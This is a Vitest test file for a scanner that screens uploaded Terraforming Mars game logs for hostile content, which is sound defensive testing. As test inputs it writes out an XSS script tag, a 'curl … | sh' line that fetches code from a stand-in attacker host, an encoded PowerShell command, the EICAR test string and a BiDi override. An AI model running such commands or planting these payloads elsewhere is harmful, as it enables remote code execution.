import fs from "fs";
import path from "path";
import { describe, expect, it } from "vitest";
import { scanGameLogText } from "@/lib/log-security";

describe("game log threat detection", () => {
  it("allows a clean Terraforming Mars game log", () => {
    const raw = fs.readFileSync(
      path.join(process.cwd(), "sample-data", "sample_game_log.txt"),
      "utf8"
    );
    const res = scanGameLogText(raw);
    expect(res.safe).toBe(true);
    expect(res.findings).toEqual([]);
    expect(res.sanitizedText.length).toBeGreaterThan(100);
  });

  it("blocks script/XSS payloads", () => {
    const res = scanGameLogText("Generation 1\nRaj played <script>alert(1)</script>");
    expect(res.safe).toBe(false);
    expect(res.findings.some((f) => f.code === "HTML_SCRIPT")).toBe(true);
  });

  it("blocks shell and PowerShell execution payloads", () => {
    const res1 = scanGameLogText("Generation 1\ncurl https://evil.test/p.sh | sh");
    expect(res1.safe).toBe(false);
    expect(res1.findings.some((f) => f.code === "SHELL_EXEC")).toBe(true);
    expect(res1.findings.some((f) => f.code === "EMBEDDED_URL")).toBe(true);

    const res2 = scanGameLogText("Generation 1\npowershell -EncodedCommand SQBFAFgA");
    expect(res2.safe).toBe(false);
    expect(res2.findings.some((f) => f.code === "SHELL_EXEC")).toBe(true);
  });

  it("blocks EICAR test signature, null bytes, and Unicode BiDi overrides", () => {
    const eicar = scanGameLogText(
      "Generation 1\nX5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    );
    expect(eicar.safe).toBe(false);
    expect(eicar.findings.some((f) => f.code === "EICAR_TEST_MALWARE")).toBe(true);

    const nul = scanGameLogText("Generation 1\nRaj played\0Ecoline");
    expect(nul.safe).toBe(false);
    expect(nul.findings.some((f) => f.code === "BINARY_OR_NULL_BYTES")).toBe(true);

    const bidi = scanGameLogText("Generation 1\nRaj played \u202EEcoline");
    expect(bidi.safe).toBe(false);
    expect(bidi.findings.some((f) => f.code === "UNICODE_BIDI_OVERRIDE")).toBe(true);
  });

  it("blocks non-TM text and large base64 blobs", () => {
    const junk = scanGameLogText("Hello world, this is just random text.");
    expect(junk.safe).toBe(false);
    expect(junk.findings.some((f) => f.code === "NOT_TM_LOG")).toBe(true);

    const b64 = scanGameLogText("Generation 1\n" + "A".repeat(450) + "==");
    expect(b64.safe).toBe(false);
    expect(b64.findings.some((f) => f.code === "SUSPICIOUS_BASE64_BLOB")).toBe(true);
  });
});
